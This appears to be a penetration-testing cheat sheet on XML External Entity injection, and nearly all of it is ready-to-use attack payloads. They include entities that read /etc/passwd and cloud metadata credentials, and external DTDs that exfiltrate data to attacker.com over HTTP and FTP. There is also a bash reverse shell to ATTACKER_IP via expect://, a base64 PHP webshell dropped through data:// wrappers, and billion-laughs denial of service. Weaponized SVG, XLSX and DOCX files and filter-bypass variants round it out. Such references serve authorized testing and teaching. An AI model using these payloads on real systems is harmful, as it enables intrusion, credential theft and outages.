# XXE Injection

> XML External Entity (XXE) Injection is a web security vulnerability that allows an attacker to interfere with an application's processing of XML data. It occurs when XML input containing a reference to an external entity is processed by a weakly configured XML parser. XXE can lead to file disclosure, server-side request forgery (SSRF), remote code execution, and denial of service attacks.

## Summary

* [Tools](#tools)
* [Detect the Vulnerability](#detect-the-vulnerability)
* [Exploits](#exploits)
  * [Classic XXE — Read Files](#classic-xxe--read-files)
  * [Classic XXE — SSRF](#classic-xxe--ssrf)
  * [Classic XXE — Denial of Service (Billion Laughs)](#classic-xxe--denial-of-service-billion-laughs)
* [Blind XXE](#blind-xxe)
  * [Out-of-Band via External DTD](#out-of-band-via-external-dtd)
  * [Error-Based XXE](#error-based-xxe)
  * [Blind XXE via Local DTD Repurposing](#blind-xxe-via-local-dtd-repurposing)
* [XXE to RCE](#xxe-to-rce)
  * [PHP expect Module](#php-expect-module)
  * [PHP Wrappers for Code Execution](#php-wrappers-for-code-execution)
* [XXE in Different Formats](#xxe-in-different-formats)
  * [XXE in SVG](#xxe-in-svg)
  * [XXE in XLSX (Excel)](#xxe-in-xlsx-excel)
  * [XXE in DOCX (Word)](#xxe-in-docx-word)
  * [XXE in SOAP](#xxe-in-soap)
  * [XXE in RSS/Atom Feeds](#xxe-in-rssatom-feeds)
* [XXE in File Upload](#xxe-in-file-upload)
* [XXE in JSON Endpoints](#xxe-in-json-endpoints)
* [Parameter Entities](#parameter-entities)
* [Encoding Bypass](#encoding-bypass)
* [WAF/Filter Bypass](#waffilter-bypass)
* [Labs](#labs)
* [References](#references)

## Tools

* [enjoiz/XXEinjector](https://github.com/enjoiz/XXEinjector) - Tool for automatic exploitation of XXE vulnerability
* [BuffaloWill/oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) - Tool for embedding XXE/XML exploits into DOCX/XLSX/PPTX
* [luisfontes19/xxexploiter](https://github.com/luisfontes19/xxexploiter) - Tool to generate XXE payloads
* [staaldraad/xxeserv](https://github.com/staaldraad/xxeserv) - Mini webserver for XXE OOB payloads
* [projectdiscovery/interactsh](https://github.com/projectdiscovery/interactsh) - OOB interaction server

## Detect the Vulnerability

Inject an XML entity and observe whether it gets processed:

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE foo [<!ENTITY xxe "testvalue">]>
<foo>&xxe;</foo>
```

If the response contains `testvalue`, the XML parser is processing entities. Try escalating:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<foo>&xxe;</foo>
```

## Exploits

### Classic XXE — Read Files

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
  <productId>&xxe;</productId>
</stockCheck>
```

Read files with special characters using PHP wrappers:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<foo>&xxe;</foo>
```

Read source code:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
<foo>&xxe;</foo>
```

Directory listing (Java-based parsers):

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///">
]>
<foo>&xxe;</foo>
```

Windows file read:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<foo>&xxe;</foo>

<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Users/Administrator/Desktop/flag.txt">
]>
<foo>&xxe;</foo>
```

### Classic XXE — SSRF

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<foo>&xxe;</foo>
```

Cloud metadata endpoints:

```xml
<!-- AWS -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/user-data/">

<!-- GCP -->
<!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/">

<!-- Azure -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/metadata/instance?api-version=2021-02-01">

<!-- Internal services -->
<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin">
<!ENTITY xxe SYSTEM "http://10.0.0.1:6379/">
<!ENTITY xxe SYSTEM "http://internal-api.local/secret">
```

Port scanning via XXE:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:22">
]>
<foo>&xxe;</foo>
<!-- Vary port number; observe response time/errors to map open ports -->
```

### Classic XXE — Denial of Service (Billion Laughs)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

Quadratic blowup (simpler, still effective):

```xml
<!DOCTYPE foo [
  <!ENTITY a "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...repeat 50KB...">
]>
<foo>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</foo>
```

## Blind XXE

### Out-of-Band via External DTD

When the response does not reflect entity content, use an external DTD to exfiltrate data via HTTP or DNS.

**Step 1 — Host malicious DTD on attacker server (`evil.dtd`):**

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfiltrate;
```

**Step 2 — Send XXE payload referencing the external DTD:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<foo>bar</foo>
```

**FTP-based exfiltration (for multi-line files):**

Malicious DTD (`evil.dtd`):

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
%eval;
%exfil;
```

Use `xxeserv` or a custom FTP server to receive multi-line data.

### Error-Based XXE

Force the parser to include file contents in an error message:

**Malicious DTD (`error.dtd`):**

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Payload:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/error.dtd">
  %xxe;
]>
<foo>bar</foo>
```

The parser error will contain the contents of `/etc/passwd` in the file path.

### Blind XXE via Local DTD Repurposing

When external connections are blocked, leverage DTD files already on the system:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<foo>bar</foo>
```

Common local DTD files to repurpose:

| OS/Application | DTD Path |
|----------------|----------|
| Linux (GNOME) | `/usr/share/yelp/dtd/docbookx.dtd` |
| Linux (libxml) | `/usr/share/xml/fontconfig/fonts.dtd` |
| Windows (MSDTD) | `C:\Windows\System32\wbem\xml\cim20.dtd` |
| Java | `jar:file:///usr/share/java/xxx.jar!/xxx.dtd` |
| Solaris | `/usr/share/lib/xml/dtd/xhtml11.dtd` |

## XXE to RCE

### PHP expect Module

If PHP's `expect` extension is loaded:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
<foo>&xxe;</foo>
```

Reverse shell via expect:

```xml
<!ENTITY xxe SYSTEM "expect://bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'">
```

### PHP Wrappers for Code Execution

Write a webshell via `php://filter`:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-decode/resource=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=">
]>
<foo>&xxe;</foo>
```

Using `data://` wrapper:

```xml
<!ENTITY xxe SYSTEM "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=">
```

## XXE in Different Formats

### XXE in SVG

SVG files are XML-based and processed by many image handlers:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

Blind SVG XXE:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">test</text>
</svg>
```

### XXE in XLSX (Excel)

XLSX files are ZIP archives containing XML files. Inject XXE into `xl/workbook.xml` or `[Content_Types].xml`:

```bash
# 1. Create or unzip an existing XLSX
mkdir xxe_xlsx && cd xxe_xlsx
unzip ../template.xlsx

# 2. Inject XXE into [Content_Types].xml
# Add before the first <Types> element:
```

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <!-- inject &xxe; into a shared string or cell value -->
</Types>
```

```bash
# 3. Repack the XLSX
zip -r ../malicious.xlsx .
```

Alternatively, inject into `xl/sharedStrings.xml`:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <si><t>&xxe;</t></si>
</sst>
```

### XXE in DOCX (Word)

Similar to XLSX, DOCX files are ZIP archives with XML:

```bash
# Unzip, modify word/document.xml, repack
unzip document.docx -d xxe_docx
# Edit word/document.xml to add DOCTYPE + entity
zip -r malicious.docx xxe_docx/*
```

Inject into `word/document.xml`:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/xxe">
]>
<!-- Insert &xxe; into a <w:t> element -->
```

### XXE in SOAP

SOAP messages are XML-based:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser>
      <username>&xxe;</username>
    </getUser>
  </soap:Body>
</soap:Envelope>
```

### XXE in RSS/Atom Feeds

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rss version="2.0">
  <channel>
    <title>&xxe;</title>
    <item>
      <title>XXE via RSS</title>
      <description>test</description>
    </item>
  </channel>
</rss>
```

## XXE in File Upload

When an application accepts file uploads and processes XML within them (images, documents, configs):

```
# Upload vectors
1. SVG image upload → XXE in SVG
2. XLSX/DOCX upload → XXE in Office XML
3. XML config upload → Direct XXE
4. SAML response → XXE in SAML XML
5. GPX file upload → XXE in GPS data
6. KML/KMZ upload → XXE in geographic data
```

Test: Upload a `.xml` file renamed to match expected extensions (e.g., `.svg`, `.gpx`).

## XXE in JSON Endpoints

If an endpoint accepts JSON, try switching to XML:

**Original request:**

```http
POST /api/user HTTP/1.1
Content-Type: application/json

{"username": "admin", "password": "test"}
```

**XXE attempt — change Content-Type:**

```http
POST /api/user HTTP/1.1
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <username>&xxe;</username>
  <password>test</password>
</root>
```

Also try `Content-Type: text/xml` if `application/xml` is rejected.

## Parameter Entities

Parameter entities (`%entity;`) are used only within the DTD, not in the document body. They are essential for blind XXE.

```xml
<!-- Regular entity (used in document body) -->
<!ENTITY xxe "value">
<foo>&xxe;</foo>

<!-- Parameter entity (used within DTD) -->
<!ENTITY % xxe "value">
%xxe;
```

Nested parameter entity trick:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrapper "<!ENTITY send SYSTEM 'http://attacker.com/?%file;'>">
%wrapper;
```

## Encoding Bypass

### UTF-7

```xml
<?xml version="1.0" encoding="UTF-7"?>
+ADw-!DOCTYPE foo +AFs-
  +ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI- +AD4-
+AF0- +AD4-
+ADw-foo+AD4- +ACY-xxe; +ADw-/foo+AD4-
```

### UTF-16

Convert the payload to UTF-16 encoding:

```bash
# Convert UTF-8 XXE payload to UTF-16
iconv -f UTF-8 -t UTF-16 xxe_payload.xml > xxe_utf16.xml
```

```xml
<?xml version="1.0" encoding="UTF-16"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

### Without `<?xml?>` Declaration

Some parsers accept XML without a declaration:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

## WAF/Filter Bypass

```xml
<!-- If ENTITY is blocked, use parameter entities -->
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>

<!-- If SYSTEM is blocked -->
<!DOCTYPE foo [
  <!ENTITY xxe PUBLIC "any" "http://attacker.com/evil.dtd">
]>

<!-- If DOCTYPE is blocked, try nested DOCTYPE -->
<!-- Some parsers process the internal subset even with an external reference -->

<!-- If file:// is blocked -->
<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">    <!-- Java -->
<!ENTITY xxe SYSTEM "jar:file:///tmp/test.jar!/test.txt">  <!-- Java -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">  <!-- PHP -->
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:25">  <!-- SSRF variant -->

<!-- URL encoding within entities -->
<!ENTITY xxe SYSTEM "file:///etc/pa%73%73wd">

<!-- CDATA wrapping to handle special characters -->
<!DOCTYPE foo [
  <!ENTITY % start "<![CDATA[">
  <!ENTITY % file SYSTEM "file:///etc/fstab">
  <!ENTITY % end "]]>">
  <!ENTITY % dtd SYSTEM "http://attacker.com/cdata.dtd">
  %dtd;
]>
<!-- cdata.dtd: <!ENTITY all "%start;%file;%end;"> -->
<foo>&all;</foo>

<!-- HTML entities to bypass keyword filters -->
<!DOCTYPE foo [
  <!ENTITY xxe SY&#x53;TEM "file:///etc/passwd">
]>

<!-- Null bytes -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/pass%00wd">
]>
```

## Labs

* [PortSwigger - Exploiting XXE using external entities to retrieve files](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files)
* [PortSwigger - Exploiting XXE to perform SSRF attacks](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf)
* [PortSwigger - Blind XXE with out-of-band interaction](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction)
* [PortSwigger - Blind XXE with out-of-band interaction via XML parameter entities](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities)
* [PortSwigger - Exploiting blind XXE to exfiltrate data using a malicious external DTD](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration)
* [PortSwigger - Exploiting blind XXE to retrieve data via error messages](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages)
* [PortSwigger - Exploiting XInclude to retrieve files](https://portswigger.net/web-security/xxe/lab-xinclude-attack)
* [PortSwigger - Exploiting XXE via image file upload](https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload)
* [PentesterLab - XXE](https://pentesterlab.com/exercises/play_xxe)
* [HackTheBox - XXE Challenges](https://www.hackthebox.com/)

## References

* [OWASP - XML External Entity (XXE) Processing](https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing)
* [OWASP - XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
* [PayloadsAllTheThings - XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
* [HackTricks - XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)
* [PortSwigger - XXE](https://portswigger.net/web-security/xxe)
* [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html)
* [Blind XXE via local DTD — Arseniy Sharoglazov](https://mohemiv.com/all/exploiting-xxe-with-local-dtd-file/)
